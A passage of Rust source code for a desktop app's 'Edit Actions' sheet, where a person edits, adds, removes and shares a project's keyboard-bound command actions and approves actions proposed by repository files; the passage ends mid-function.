//! Edit Actions: a sheet over the dimmed window with a project's actions on
//! the left, what its own files propose under them with a tick each, and
//! the chosen action's form on the right. A field is kept as it is left,
//! and says Saved; a choice is kept as it is made. Nothing runs from here:
//! what the project's files propose waits for a person's tick and Keep.
use super::super::{
    card::{self, Paint},
    glyphs::Style,
    icons::Icon,
    look::{self as the, Kind, State},
    page::{self as shared, Bit, Button, Head, Main, Question, Tone},
    renderer::{Align, Mark},
    sidebar::Rect,
    text_field::{TextField, visible},
    text_keys,
    theme::{Rgb, Theme, scale},
};
use super::{Action, Told, icon_name};
use desktop::window::{Event, KeyKind, MouseKind, View, modifiers};
use std::collections::BTreeSet;
use std::fmt::Write as _;
use std::time::Instant;

const WIDE: f64 = 820.;
const HIGH: f64 = 600.;
/// The air between the head, or its notice, and the list and form.
const UNDER_HEAD: f64 = 12.;
const ROW: f64 = 46.;
const FIELD: f64 = 30.;
const MARGIN: f64 = 24.;

const RETURN: u16 = 0x24;
const ENTER: u16 = 0x4c;
const ESCAPE: u16 = 0x35;
const TAB: u16 = 0x30;

/// What a menu of the form chooses.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Choice {
    Icon,
    Key,
    When,
    Kept,
    /// The head's "…": Remove, and the button of the chosen action's state
    /// where the head has no room for it.
    More,
}

/// A field of the form.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum Field {
    Name,
    Command,
}

/// What is chosen in the list; what the sheet opens on.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum Chosen {
    Action(String),
    Proposal(String),
    New,
}

/// What a press can land on.
#[derive(Debug, Clone, PartialEq, Eq)]
enum Spot {
    Close,
    /// The head's Add Action: a new action, or on its form, keeping it.
    Main,
    /// The head's "…".
    More,
    Row(String),
    Proposal(String),
    Tick(String),
    New,
    Keep,
    Field(Field),
    Select(Choice),
    Opens,
    Allow,
    Deny,
    Remove,
    RemoveYes,
    RemoveNo,
    Add,
    Setup,
    Retry,
}

/// What the window does for the page.
pub enum Outcome {
    Stay,
    Close,
    /// Requests to its computer, one after another: the words after
    /// `projects actions ROOT`.
    Ask(Vec<Vec<String>>),
    /// A request that is worded once the one before it is answered.
    Later(Box<Later>),
    /// A menu of choices under a control: each title, its value, whether it
    /// holds.
    Menu(Choice, Vec<(String, String, bool)>, Rect),
    /// The card of the project's setup.
    Setup,
}

/// What was changed of an action while its new name was on its way: its id
/// follows its name, and is another one once that is kept.
pub struct Later {
    action: Action,
    name: String,
    words: Vec<String>,
}

impl Later {
    /// The requests, by the list the name was answered with; none where it
    /// was refused, and the action is as it was. The name is not asked for
    /// twice.
    pub fn asks(self, told: Option<&str>) -> Vec<Vec<String>> {
        let words: Vec<String> = self.words.chunks(2).filter(|option| **option != ["--name", self.name.as_str()]).flatten().cloned().collect();
        if words.is_empty() {
            return vec![];
        }
        let list = told.and_then(Told::of).map(|told| told.actions.list).unwrap_or_default();
        vec![editing(list.iter().find(|a| a.name.eq_ignore_ascii_case(&self.name)).unwrap_or(&self.action), words)]
    }
}

pub struct Page {
    pub root: String,
    project: String,
    told: Option<Told>,
    says: Option<String>,
    /// Requests on their way, answered in turn: what they change shows once
    /// they are back.
    flying: usize,
    chosen: Option<Chosen>,
    name: TextField,
    command: TextField,
    /// What the fields said as they were last filled, to know what the
    /// person changed in them since.
    filled: [String; 2],
    focus: Option<Field>,
    /// A new action's name and command, not added yet, while another row is
    /// chosen: New Action has them again.
    aside: Option<(String, String)>,
    /// What was pressed as a field was left, done once its computer has kept
    /// what the field says.
    then: Option<Spot>,
    /// What the fields said as their computer refused it: left again as it
    /// is, it is given up.
    refused: Option<(String, String)>,
    ticks: BTreeSet<String>,
    /// What was kept last, and when: it says Saved for a moment.
    saved: Option<(Spot, Instant)>,
    /// What the answer on its way keeps, and the name to choose by after
    /// an action was added or renamed.
    keeping: Option<Spot>,
    choose_name: Option<String>,
    pointer: Option<(f64, f64)>,
    held: Option<Spot>,
    /// Remove was chosen: the head asks before it goes.
    removing: bool,
    /// How far the list is scrolled, in points; and whether what is chosen
    /// is to be in sight, as it is until the wheel goes elsewhere.
    top: f64,
    follows: bool,
    /// The repository's keys this sheet showed, told to its computer.
    seen: BTreeSet<String>,
    /// A tip of the sheet is shown.
    pub tipped: bool,
}

/// The parts of the sheet, where they are.
struct Layout {
    sheet: Rect,
    head: shared::HeadLaid,
    /// The repository's file that cannot be read, said under the head.
    notice: Option<shared::NoticeLaid>,
    list: Rect,
    /// Where the list's rows are in sight, how far they are scrolled there
    /// and how far they can be.
    view: Rect,
    top: i32,
    end: i32,
    /// The rows in sight, whole: one that the view cuts is pressed only
    /// where it is seen, as `spots` has it.
    rows: Vec<(Spot, Rect)>,
    spots: Vec<(Spot, Rect)>,
    /// Words, each with its place, style and ink; and how many of them, and
    /// of the icons, are the list's own.
    words: Vec<(String, Rect, Style, Ink)>,
    icons: Vec<(Icon, Rect, Ink)>,
    listed: (usize, usize),
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum Ink {
    Label,
    Secondary,
    Tertiary,
    Blocked,
    /// A ticked box: filled, with a white check, as Ship's files are.
    Ticked,
}

impl Page {
    /// The sheet of a project, on what is `chosen`: an action, or a new
    /// one with its name to type; else on the first there is. `unadded` are
    /// the name and command of a new action left in it before: with nothing
    /// chosen, it opens on them.
    pub fn new(root: String, project: String, chosen: Option<Chosen>, unadded: Option<(String, String)>) -> Page {
        let first = chosen.or_else(|| unadded.is_some().then_some(Chosen::New));
        let mut page = Page {
            root,
            project,
            told: None,
            says: None,
            flying: 0,
            chosen: None,
            name: TextField::default(),
            command: TextField::default(),
            filled: Default::default(),
            focus: None,
            aside: unadded,
            then: None,
            refused: None,
            ticks: BTreeSet::new(),
            saved: None,
            keeping: None,
            choose_name: None,
            pointer: None,
            held: None,
            removing: false,
            top: 0.,
            follows: true,
            seen: BTreeSet::new(),
            tipped: false,
        };
        if let Some(first) = first {
            page.turn_to(first);
        }
        page
    }

    /// A request of the sheet is on its way.
    pub fn asked(&mut self) {
        self.flying += 1;
    }

    /// What its computer answered: the list as it is now.
    pub fn told(&mut self, body: &str) {
        self.flying = self.flying.saturating_sub(1);
        self.shows(body);
    }

    /// The list and the form say what `body` does. What the person changed
    /// in a field meanwhile stays in it.
    fn shows(&mut self, body: &str) {
        let Some(told) = Told::of(body) else {
            self.says = Some("Update Moonship on this computer to keep actions.".into());
            self.then = None;
            return;
        };
        self.says = None;
        let unadded = self.unadded();
        // An id follows its name, and one that is renamed may leave its own
        // to another: what is chosen, and what was pressed meanwhile, are
        // known again by their names.
        let before = match &self.chosen {
            Some(Chosen::Action(id)) => Some(Chosen::Action(self.again(&told, id).unwrap_or_else(|| id.clone()))),
            Some(Chosen::Proposal(id)) => Some(Chosen::Proposal(self.found_again(&told, id).unwrap_or_default())),
            chosen => chosen.clone(),
        };
        if let Some(Spot::Row(id)) = &self.then {
            self.then = self.again(&told, id).map(Spot::Row);
        }
        self.chosen.clone_from(&before);
        // What the last request changed; those before it say nothing of it.
        let settled = self.flying == 0;
        let mut renamed = false;
        if settled
            && let Some(name) = self.choose_name.take()
            && let Some(action) = told.actions.list.iter().find(|a| a.name.eq_ignore_ascii_case(&name))
        {
            renamed = matches!(self.keeping, Some(Spot::Field(_)));
            self.chosen = Some(Chosen::Action(action.id.clone()));
        }
        // A new action that is in the list was added.
        let added = unadded.as_ref().and_then(|words| told.actions.list.iter().find(|a| says(a, words))).map(|a| a.id.clone());
        if let Some(id) = added.as_ref().filter(|_| self.chosen == Some(Chosen::New)) {
            self.chosen = Some(Chosen::Action(id.clone()));
        }
        // Ticks of what is no longer proposed go.
        self.ticks = self.ticks.iter().filter_map(|id| self.found_again(&told, id)).collect();
        let still = match &self.chosen {
            Some(Chosen::Action(id)) => told.actions.by_id(id).is_some(),
            Some(Chosen::Proposal(id)) => told.proposed.iter().any(|p| &p.id == id),
            Some(Chosen::New) => true,
            None => false,
        };
        if !still {
            // The first of its own; else the first the project proposes;
            // else its setup; else a new one.
            let own = told.actions.list.iter().find(|a| !a.setup()).map(|a| Chosen::Action(a.id.clone()));
            let proposed = told.proposed.first().map(|p| Chosen::Proposal(p.id.clone()));
            let setup = told.actions.list.first().map(|a| Chosen::Action(a.id.clone()));
            self.chosen = Some(own.or(proposed).or(setup).unwrap_or(Chosen::New));
        }
        // Remove's question is of the action chosen when it was asked: it
        // goes once the list chooses another, and is never answered for it.
        let turned = self.chosen != before;
        if turned {
            self.removing = false;
            self.follows = true;
        }
        if settled && let Some(spot) = self.keeping.take() {
            self.saved = Some((spot, Instant::now()));
            self.refused = None;
        }
        self.told = Some(told);
        if self.chosen != Some(Chosen::New) {
            self.aside = unadded.filter(|_| added.is_none());
        }
        if turned && !renamed {
            self.focus = None;
        }
        self.fill(!turned || renamed);
    }

    /// The id that the action `id` of the list shown has in `told`.
    fn again(&self, told: &Told, id: &str) -> Option<String> {
        let list = &told.actions.list;
        let was = self.told.as_ref().and_then(|t| t.actions.by_id(id));
        let named = was.and_then(|was| list.iter().find(|a| a.name.eq_ignore_ascii_case(&was.name)));
        named.or_else(|| list.iter().find(|a| a.id == id)).map(|a| a.id.clone())
    }

    /// The id that what the files proposed as `id` has in `told`: none once
    /// it is proposed no more.
    fn found_again(&self, told: &Told, id: &str) -> Option<String> {
        let Some(shown) = &self.told else { return Some(id.to_owned()) };
        let name = &shown.proposed.iter().find(|p| p.id == id)?.name;
        told.proposed.iter().find(|p| p.name == *name).map(|p| p.id.clone())
    }

    /// Opened again, on what is `chosen`: as a press on its row does.
    pub fn choose(&mut self, chosen: Option<Chosen>) -> Outcome {
        match chosen {
            Some(Chosen::New) => self.press(Spot::New),
            Some(Chosen::Action(id)) => self.press(Spot::Row(id)),
            Some(Chosen::Proposal(id)) => self.press(Spot::Proposal(id)),
            None => Outcome::Stay,
        }
    }

    /// A change its computer refused, with what it says now where it could
    /// be read again: a press on what the file no longer says shows what
    /// it says now. What was typed stays in its field, to be put right or
    /// sent again.
    pub fn refused(&mut self, message: String, now: Option<&str>) {
        self.flying = self.flying.saturating_sub(1);
        // It is said of the last request alone; those before it change
        // nothing of what waits for that one.
        let kept = if self.flying == 0 {
            self.choose_name = None;
            self.then = None;
            self.keeping.take()
        } else {
            None
        };
        if let Some(body) = now {
            self.shows(body);
        }
        self.says = Some(message);
        if let Some(Spot::Field(field)) = kept
            && self.action().is_some()
        {
            self.refused = Some(self.words());
            self.focus = self.focus.or(Some(field));
        }
    }

    /// What was pressed as a field was left, now that its computer has kept
    /// what the field says.
    pub fn goes_on(&mut self, size: (usize, usize), scale: f64) -> Outcome {
        if self.flying > 0 {
            return Outcome::Stay;
        }
        match self.then.take() {
            None => Outcome::Stay,
            // The other field, left while the first was on its way: the one
            // that has the keys now is still written.
            Some(Spot::Field(_)) => self.change(self.focus, true).unwrap_or(Outcome::Stay),
            Some(spot @ (Spot::Select(_) | Spot::More)) => self.menu_under(&spot, &self.lay_out(size, scale)),
            Some(spot) => self.press(spot),
        }
    }

    /// The sheet goes, whatever is in front next: what a field says is kept
    /// all the same.
    pub fn goes(&mut self) -> Outcome {
        self.focus = None;
        let name = self.choose_name.clone().filter(|_| self.keeping_words());
        let Some((field, action, words)) = self.changed(None, false) else { return Outcome::Stay };
        match name {
            Some(name) => Outcome::Later(Box::new(Later { action, name, words })),
            None => self.ask(Spot::Field(field), vec![editing(&action, words)]),
        }
    }

    /// A new action's name and command, where some were typed and it is not
    /// added yet.
    pub fn unadded(&self) -> Option<(String, String)> {
        let words = if self.chosen == Some(Chosen::New) { self.words() } else { self.aside.clone()? };
        (!words.0.trim().is_empty() || !words.1.trim().is_empty()).then_some(words)
    }

    /// Whether a project's list, as its computer tells it, holds the new
    /// action of these words.
    pub fn holds(body: &str, words: &(String, String)) -> bool {
        Told::of(body).is_some_and(|told| told.actions.list.iter().any(|a| says(a, words)))
    }

    fn words(&self) -> (String, String) {
        (self.name.value.clone(), self.command.value.clone())
    }

    /// The form turns to what is `chosen`. A new action's words are set
    /// aside as it turns from them, and are there again as it comes back.
    fn turn_to(&mut self, chosen: Chosen) {
        self.aside = self.unadded();
        self.removing = false;
        self.says = None;
        self.saved = None;
        self.keeping = None;
        self.choose_name = None;
        self.refused = None;
        self.focus = None;
        self.follows = true;
        self.chosen = Some(chosen);
        if self.chosen == Some(Chosen::New) {
            let (name, command) = self.aside.take().unwrap_or_default();
            // On what is still to type.
            self.focus = Some(if command.is_empty() && !name.is_empty() { Field::Command } else { Field::Name });
            self.name = TextField::new(name, false);
            self.command = TextField::new(command, false);
            self.filled = Default::default();
        } else {
            self.fill(false);
        }
    }

    /// A repository's key the form shows that the person had not seen: it
    /// runs its action from now on, which its computer is told once.
    pub fn seeing(&mut self) -> Outcome {
        let Some(mark) = self.action().map(|a| a.unseen.clone()).filter(|mark| !mark.is_empty()) else { return Outcome::Stay };
        if !self.seen.insert(mark.clone()) {
            return Outcome::Stay;
        }
        Outcome::Ask(vec![vec!["seen".into(), mark]])
    }

    /// What the form says under the key of `action`, in the caution ink,
    /// where an action of the person's own holds the same key: which one
    /// it runs. The key's name says the rest.
    fn key_says(&self, action: &Action) -> Option<String> {
        let actions = self.told.as_ref().map(|t| &t.actions).filter(|actions| actions.held(action))?;
        let key = key_words(action.key);
        let own = actions.list.iter().find(|a| a.own() && a.key == action.key).map(|a| a.name.trim()).filter(|name| !name.is_empty());
        Some(match own {
            Some(name) => format!("{key} runs your own action “{name}”, so it does not run this one."),
            None => format!("{key} runs an action of your own, so it does not run this one."),
        })
    }

    /// The chosen action's state, as the head says it, whether it waits
    /// for the person, and the button that changes it: the setup's, and a
    /// repository's own moment.
    fn state(&self) -> Option<(&'static str, bool, Spot)> {
        let action = self.action()?;
        if action.setup() {
            return Some(if action.on { (SETUP_ON, false, Spot::Setup) } else { (SETUP_OFF, false, Spot::Setup) });
        }
        if action.shared() && !action.when.is_empty() {
            return Some(if action.on { (ALLOWED, false, Spot::Deny) } else { (WAITS, true, Spot::Allow) });
        }
        None
    }

    /// What the notice under the head says where the repository's file
    /// cannot be read.
    fn broken(&self) -> Option<String> {
        let told = self.told.as_ref().filter(|t| t.broken)?;
        let file = if told.file.is_empty() { ".moonship/actions.json" } else { told.file.as_str() };
        Some(format!("{file} cannot be read: its actions are left out, and nothing is written over it."))
    }

    /// The question Remove asks, of the chosen action.
    fn asks(&self) -> Option<String> {
        let action = self.action().filter(|_| self.removing)?;
        Some(if action.shared() { format!("Remove {} from the repository for everyone?", action.name) } else { format!("Remove {}? Its key goes with it.", action.name) })
    }

    /// The sheet's head: its name and the project; the chosen action's
    /// setup or repository state with the button that changes it; Add
    /// Action, the one blue; "…" with Remove; ×. Remove's question stands
    /// in it while it is asked.
    fn with_head<R>(&self, f: impl FnOnce(&Head<'_>) -> R) -> R {
        let state = self.state();
        let words = state.as_ref().map(|(_, _, spot)| self.button_words(spot)).unwrap_or_default();
        let bits: Vec<Bit<'_>> = state.iter().map(|(says, waits, _)| if *waits { Bit::new(says).icon(Tone::Warn.icon(), Tone::Warn) } else { Bit::new(says) }).collect();
        let plain: Vec<Button<'_>> = state.iter().map(|_| Button::words(&words)).collect();
        let asks = self.asks();
        f(&Head {
            name: "Actions",
            number: Some(&self.project),
            state: &bits,
            plain: &plain,
            main: Some(Main { icon: Some(Icon::Plus), off: self.told.is_none(), ..Main::new("Add Action") }),
            more: self.action().is_some_and(|a| !a.setup()),
            close: true,
            question: asks.as_deref().map(|words| Question { words, cancel: "Cancel", go: "Remove", danger: true }),
            rule: true,
            ..Head::default()
        })
    }

    /// What a part of the head is, as a press lands on it.
    fn head_spot(&self, part: shared::Part) -> Option<Spot> {
        match part {
            shared::Part::Close => Some(Spot::Close),
            shared::Part::Main => Some(Spot::Main),
            shared::Part::More => Some(Spot::More),
            shared::Part::Plain(0) => self.state().map(|(_, _, spot)| spot),
            shared::Part::Cancel => Some(Spot::RemoveNo),
            shared::Part::Go => Some(Spot::RemoveYes),
            _ => None,
        }
    }

    /// The tip under the pointer: the head's icons, and a proposal's tick.
    pub fn tip(&self, size: (usize, usize), scale: f64, x: f64, y: f64) -> Option<String> {
        let l = self.lay_out(size, scale);
        if let Some(tip) = shared::head_tip(&l.head, x as i32, y as i32) {
            return Some(tip);
        }
        l.spots.iter().any(|(spot, r)| matches!(spot, Spot::Tick(_)) && r.contains(x, y)).then(|| TICK_TIP.to_owned())
    }

    fn action(&self) -> Option<&Action> {
        let Some(Chosen::Action(id)) = &self.chosen else { return None };
        self.told.as_ref()?.actions.by_id(id)
    }

    fn proposal(&self) -> Option<&Action> {
        let Some(Chosen::Proposal(id)) = &self.chosen else { return None };
        self.told.as_ref()?.proposed.iter().find(|p| &p.id == id)
    }

    /// The fields say what the chosen action is; where `keep`, what the
    /// person changed in one since it was filled stays in it. A new action's
    /// are the person's own.
    fn fill(&mut self, keep: bool) {
        if self.chosen == Some(Chosen::New) {
            return;
        }
        let now = self.action().map(|a| [a.name.clone(), a.command.clone()]).unwrap_or_default();
        for (field, now) in FIELDS.into_iter().zip(now) {
            let was = std::mem::replace(&mut self.filled[field as usize], now.clone());
            let text = self.field(field);
            let changed = keep && text.value.trim() != was.trim();
            // One that says it already keeps its caret and what is selected.
            if !changed && (!keep || text.value != now) {
                *text = TextField::new(now, false);
            }
        }
    }

    fn field(&mut self, field: Field) -> &mut TextField {
        match field {
            Field::Name => &mut self.name,
            Field::Command => &mut self.command,
        }
    }

    /// The request that keeps what the person changed in the fields, but
    /// for the one still written; none where nothing changed.
    fn change(&mut self, but: Option<Field>, again: bool) -> Option<Outcome> {
        let (field, action, words) = self.changed(but, again)?;
        Some(self.ask(Spot::Field(field), vec![editing(&action, words)]))
    }

    /// What the person changed in the fields: the last of them, the action,
    /// and the options that say it. A field left empty says again what its
    /// action does. `again` takes also what was refused before.
    fn changed(&mut self, but: Option<Field>, again: bool) -> Option<(Field, Action, Vec<String>)> {
        let action = self.action().filter(|a| !a.setup()).cloned()?;
        let given_up = !again && self.refused.take().is_some_and(|refused| refused == self.words());
        if given_up {
            self.says = None;
        }
        let mut words = vec![];
        let mut kept = None;
        for (field, old, flag) in [(Field::Command, &action.command, "--command"), (Field::Name, &action.name, "--name")] {
            let value = self.field(field).value.trim().to_owned();
            // Only what was typed over what the field was given.
            if but == Some(field) || value == *old || value == self.filled[field as usize].trim() {
                continue;
            }
            if value.is_empty() || given_up {
                *self.field(field) = TextField::new(old.clone(), false);
                if value.is_empty() {
                    self.says = Some(if field == Field::Name { "An action needs a name." } else { "An action needs a command." }.into());
                }
                continue;
            }
            if field == Field::Name {
                self.choose_name = Some(value.clone());
            }
            kept = Some(field);
            words.extend([flag.to_owned(), value]);
        }
        kept.map(|field| (field, action, words))
    }

    /// Whether what a field says is on its way to its computer.
    fn keeping_words(&self) -> bool {
        self.flying > 0 && matches!(self.keeping, Some(Spot::Field(_)))
    }

    /// The field with the keys is left, for `then`: what it says is kept
    /// first, if it changed. None where nothing is in the way of it.
    /// What a field said before may still be on its way: an action's id
    /// follows its name, so all that comes after waits for it.
    fn leaves_for(&mut self, then: Option<Spot>) -> Option<Outcome> {
        if self.keeping_words() {
            self.then = then;
            return Some(Outcome::Stay);
        }
        self.then = None;
        self.focus = None;
        let kept = self.change(None, false)?;
        self.then = then;
        Some(kept)
    }

    /// The keys go to `field`: what the other one says is kept.
    fn go_to(&mut self, field: Field) -> Outcome {
        let left = self.focus.replace(field).filter(|left| *left != field);
        let Some(left) = left.filter(|_| self.chosen != Some(Chosen::New)) else { return Outcome::Stay };
        if self.keeping_words() {
            self.then = Some(Spot::Field(left));
            return Outcome::Stay;
        }
        self.then = None;
        self.change(Some(field), false).unwrap_or(Outcome::Stay)
    }

    fn ask(&mut self, spot: Spot, asks: Vec<Vec<String>>) -> Outcome {
        self.says = None;
        self.saved = None;
        self.keeping = Some(spot);
        Outcome::Ask(asks)
    }

    /// The least key no other action has, for one that is added.
    fn free_key(&self, taken: &[u8]) -> Option<u8> {
        let list = self.told.as_ref().map(|t| &t.actions.list[..]).unwrap_or_default();
        (1..=9).find(|k| !list.iter().any(|a| a.key == *k) && !taken.contains(k))
    }

    /// The words that add an action as it is, with a key no other has.
    pub(crate) fn adding(action: &Action, key: Option<u8>) -> Vec<String> {
        let mut words = vec!["add".to_owned(), action.name.clone(), action.command.clone(), "--icon".into(), if action.icon.is_empty() { "play".into() } else { action.icon.clone() }];
        if let Some(key) = key {
            words.extend(["--key".to_owned(), key.to_string()]);
        }
        if action.opens {
            words.push("--opens".into());
        }
        if !action.when.is_empty() {
            words.extend(["--when".to_owned(), action.when.clone()]);
        }
        words
    }

    /// A value chosen from a control's menu.
    pub fn chosen(&mut self, choice: Choice, value: &str) -> Outcome {
        let Some(action) = self.action().cloned() else { return Outcome::Stay };
        let mut asks = vec![];
        let flag = match choice {
            Choice::More => {
                let spot = match value {
                    "remove" => Spot::Remove,
                    "setup" => Spot::Setup,
                    "allow" => Spot::Allow,
                    "deny" => Spot::Deny,
                    _ => return Outcome::Stay,
                };
                return self.press(spot);
            }
            Choice::Icon => "--icon",
            Choice::Key => {
                // A key another action has moves to this one.
                if let Ok(key) = value.parse::<u8>()
                    && key > 0
                {
                    let list = self.told.as_ref().map(|t| &t.actions.list[..]).unwrap_or_default();
                    for other in list.iter().filter(|a| takes(&action, a, key)) {
                        asks.push(editing(other, ["--key".into(), "0".into()]));
                    }
                }
                "--key"
            }
            Choice::When => "--when",
            Choice::Kept => {
                asks.push(editing(&action, [if value == "repository" { "--shared" } else { "--own" }.into()]));
                return self.ask(Spot::Select(choice), asks);
            }
        };
        asks.push(editing(&action, [flag.into(), value.into()]));
        self.ask(Spot::Select(choice), asks)
    }

    /// The menu of a control: its titles, values, and the one that holds.
    fn menu(&self, choice: Choice) -> Vec<(String, String, bool)> {
        let Some(action) = self.action() else { return vec![] };
        match choice {
            Choice::Icon => crate::projects::actions::ICONS.iter().map(|icon| (icon_name(icon).to_owned(), (*icon).to_owned(), action.icon == *icon)).collect(),
            Choice::Key => {
                let list = self.told.as_ref().map(|t| &t.actions.list[..]).unwrap_or_default();
                let mut items = vec![("None".to_owned(), "0".to_owned(), action.key == 0)];
                for key in 1..=9u8 {
                    let other = list.iter().find(|a| takes(action, a, key));
                    let title = match other {
                        Some(other) => format!("{} · now {}", key_words(key), other.name),
                        None => key_words(key),
                    };
                    items.push((title, key.to_string(), action.key == key));
                }
                items
            }
            Choice::When => WHEN.iter().map(|(word, title, _)| ((*title).to_owned(), if word.is_empty() { "never".to_owned() } else { (*word).to_owned() }, action.when == *word)).collect(),
            Choice::Kept => vec![
                ("On This Computer".to_owned(), "own".to_owned(), !action.shared()),
                ("In the Repository".to_owned(), "repository".to_owned(), action.shared()),
            ],
            Choice::More => vec![],
        }
    }

    /// The head's "…": the button of the chosen action's state where the
    /// head had no room for it, then Remove.
    fn more_menu(&self, layout: &Layout) -> Vec<(String, String, bool)> {
        let mut items = vec![];
        if let Some((_, _, spot)) = self.state().filter(|_| layout.head.folded.contains(&shared::Part::Plain(0))) {
            let value = match spot {
                Spot::Setup => "setup",
                Spot::Allow => "allow",
                _ => "deny",
            };
            items.push((self.button_words(&spot), value.to_owned(), false));
        }
        if let Some(action) = self.action().filter(|a| !a.setup()) {
            items.push((if action.shared() { "Remove from Repository…" } else { "Remove Action…" }.to_owned(), "remove".to_owned(), false));
        }
        items
    }

    pub fn input(&mut self, view: View, event: &Event, size: (usize, usize), scale: f64) -> Outcome {
        view.request_frame();
        let layout = self.lay_out(size, scale);
        match &*text_keys::made(event) {
            Event::Key(key) if key.kind == Some(KeyKind::Down) && !key.composing => {
                match key.code {
                    // What was changed in the field is given up; a new
                    // action's words stay.
                    ESCAPE if self.focus.is_some() => {
                        if let Some(field) = self.focus.take().filter(|_| self.chosen != Some(Chosen::New)) {
                            *self.field(field) = TextField::new(self.filled[field as usize].clone(), false);
                        }
                        return Outcome::Stay;
                    }
                    ESCAPE if self.removing => {
                        self.removing = false;
                        return Outcome::Stay;
                    }
                    ESCAPE => return Outcome::Close,
                    RETURN | ENTER if self.focus.is_some() => {
                        if self.chosen == Some(Chosen::New) {
                            return self.add();
                        }
                        let left = self.focus.take();
                        if self.keeping_words() {
                            self.then = left.map(Spot::Field);
                            return Outcome::Stay;
                        }
                        return self.change(None, true).unwrap_or(Outcome::Stay);
                    }
                    TAB if self.focus.is_some() => {
                        let next = if self.focus == Some(Field::Name) { Field::Command } else { Field::Name };
                        let outcome = self.go_to(next);
                        self.field(next).select_all();
                        return outcome;
                    }
                    _ => {}
                }
                if let Some(field) = self.focus
                    && self.editable()
                {
                    self.field(field).edit_key(view, key);
                }
                Outcome::Stay
            }
            Event::Text(text) | Event::Paste(text) => {
                if let Some(field) = self.focus
                    && self.editable()
                {
                    // A command pasted on several lines stays one line here:
                    // its shell takes it as written.
                    self.field(field).insert(text, matches!(event, Event::Paste(_)));
                }
                Outcome::Stay
            }
            Event::Marked { text, selected } => {
                if let Some(field) = self.focus {
                    let field = self.field(field);
                    field.composing.clone_from(text);
                    field.composing_cursor = *selected;
                }
                Outcome::Stay
            }
            Event::Copy => {
                if let Some(field) = self.focus
                    && let Some(text) = self.field(field).selected_text().map(str::to_owned)
                {
                    let _ = view.set_pasteboard_text(&text);
                }
                Outcome::Stay
            }
            Event::Scroll(scroll) => {
                if layout.view.contains(scroll.x, scroll.y) {
                    let by = if scroll.precise { scroll.dy / scale } else { scroll.dy * ROW };
                    self.top = crate::between(f64::from(layout.top) / scale - by, 0., f64::from(layout.end) / scale);
                    self.follows = false;
                }
                Outcome::Stay
            }
            Event::Left => {
                self.pointer = None;
                Outcome::Stay
            }
            Event::Mouse(mouse) => self.mouse(mouse, &layout, scale),
            _ => Outcome::Stay,
        }
    }

    /// Whether the fields take what is typed: an action of the person's or
    /// of the repository, or a new one; not the setup, nor a proposal.
    fn editable(&self) -> bool {
        match &self.chosen {
            Some(Chosen::New) => true,
            Some(Chosen::Action(_)) => self.action().is_some_and(|a| !a.setup()),
            _ => false,
        }
    }

    /// Whether a field of it has the keyboard.
    pub fn typing(&self) -> bool {
        self.focus.is_some() && self.editable()
    }

    pub fn select_all(&mut self) {
        if let Some(field) = self.focus {
            self.field(field).select_all();
        }
    }

    fn mouse(&mut self, mouse: &desktop::window::Mouse, layout: &Layout, scale: f64) -> Outcome {
        self.pointer = Some((mouse.x, mouse.y));
        let spot = layout.spots.iter().rev().find(|(_, r)| r.contains(mouse.x, mouse.y)).map(|(spot, _)| spot.clone());
        match mouse.kind {
            MouseKind::Down if layout.head.unseen(mouse.x, mouse.y) => Outcome::Stay,
            MouseKind::Down if mouse.button == 0 => {
                if !layout.sheet.contains(mouse.x, mouse.y) {
                    return self.press(Spot::Close);
                }
                if let Some(Spot::Field(field)) = spot {
                    if !self.editable() {
                        return Outcome::Stay;
                    }
                    let left = self.go_to(field);
                    let r = layout.spots.iter().find(|(s, _)| *s == Spot::Field(field)).map(|(_, r)| *r).unwrap_or_default();
                    let inner = Rect { x: r.x + px(10., scale), width: r.width - px(20., scale), ..r };
                    let extend = mouse.modifiers & modifiers::SHIFT != 0;
                    let text = self.field(field);
                    text.locate_in(face(field), mouse.x, inner, scale, extend, mouse.clicks);
                    text.dragging = true;
                    return left;
                }
                // A menu opens on the press, as everywhere.
                if let Some(under @ (Spot::Select(_) | Spot::More)) = &spot {
                    return match self.leaves_for(Some(under.clone())) {
                        Some(kept) => kept,
                        None => self.menu_under(under, layout),
                    };
                }
                self.held = spot;
                Outcome::Stay
            }
            MouseKind::Dragged => {
                if let Some(field) = self.focus
                    && let Some(r) = layout.spots.iter().find(|(s, _)| *s == Spot::Field(field)).map(|(_, r)| *r)
                {
                    let inner = Rect { x: r.x + px(10., scale), width: r.width - px(20., scale), ..r };
                    let text = self.field(field);
                    if text.dragging {
                        text.locate_in(face(field), mouse.x, inner, scale, true, 1);
                    }
                }
                Outcome::Stay
            }
            MouseKind::Up => {
                if let Some(field) = self.focus {
                    self.field(field).dragging = false;
                }
                let Some(held) = self.held.take() else { return Outcome::Stay };
                if spot.as_ref() != Some(&held) || mouse.clicks > 1 {
                    return Outcome::Stay;
                }
                self.press(held)
            }
            _ => Outcome::Stay,
        }
    }

    /// The menu of a control of the form or of the head's "…", under it.
    fn menu_under(&self, spot: &Spot, layout: &Layout) -> Outcome {
        let Some(r) = layout.spots.iter().find(|(s, _)| s == spot).map(|(_, r)| *r) else { return Outcome::Stay };
        match spot {
            Spot::Select(choice) => Outcome::Menu(*choice, self.menu(*choice), r),
            _ => Outcome::Menu(Choice::More, self.more_menu(layout), r),
        }
    }

    /// × by its key.
    pub fn close(&mut self) -> Outcome {
        self.press(Spot::Close)
    }

    fn press(&mut self, spot: Spot) -> Outcome {
        // × again, while what a field says is still on its way: it closes.
        if spot == Spot::Close && self.then == Some(Spot::Close) {
            return Outcome::Close;
        }
        // A tick is of no action: it waits for nothing.
        if let Spot::Tick(id) = &spot {
            if !self.ticks.remove(id) {
                self.ticks.insert(id.clone());
            }
            return self.leaves_for(None).unwrap_or(Outcome::Stay);
        }
        if let Some(kept) = self.leaves_for(Some(spot.clone())) {
            return kept;
        }
        match spot {
            Spot::Close => Outcome::Close,
            Spot::Row(id) => {
                self.turn_to(Chosen::Action(id));
                Outcome::Stay
            }
            Spot::Proposal(id) => {
                self.turn_to(Chosen::Proposal(id));
                Outcome::Stay
            }
            // Add Action, the head's blue, does what Return does: on the
            // new action's form it keeps it.
            Spot::Main if self.told.is_none() => Outcome::Stay,
            Spot::Main if self.chosen == Some(Chosen::New) => self.add(),
            Spot::New | Spot::Main => {
                self.turn_to(Chosen::New);
                Outcome::Stay
            }
            Spot::Keep => {
                // Pressed again: they are on their way.
                if self.flying > 0 && self.keeping == Some(Spot::Keep) {
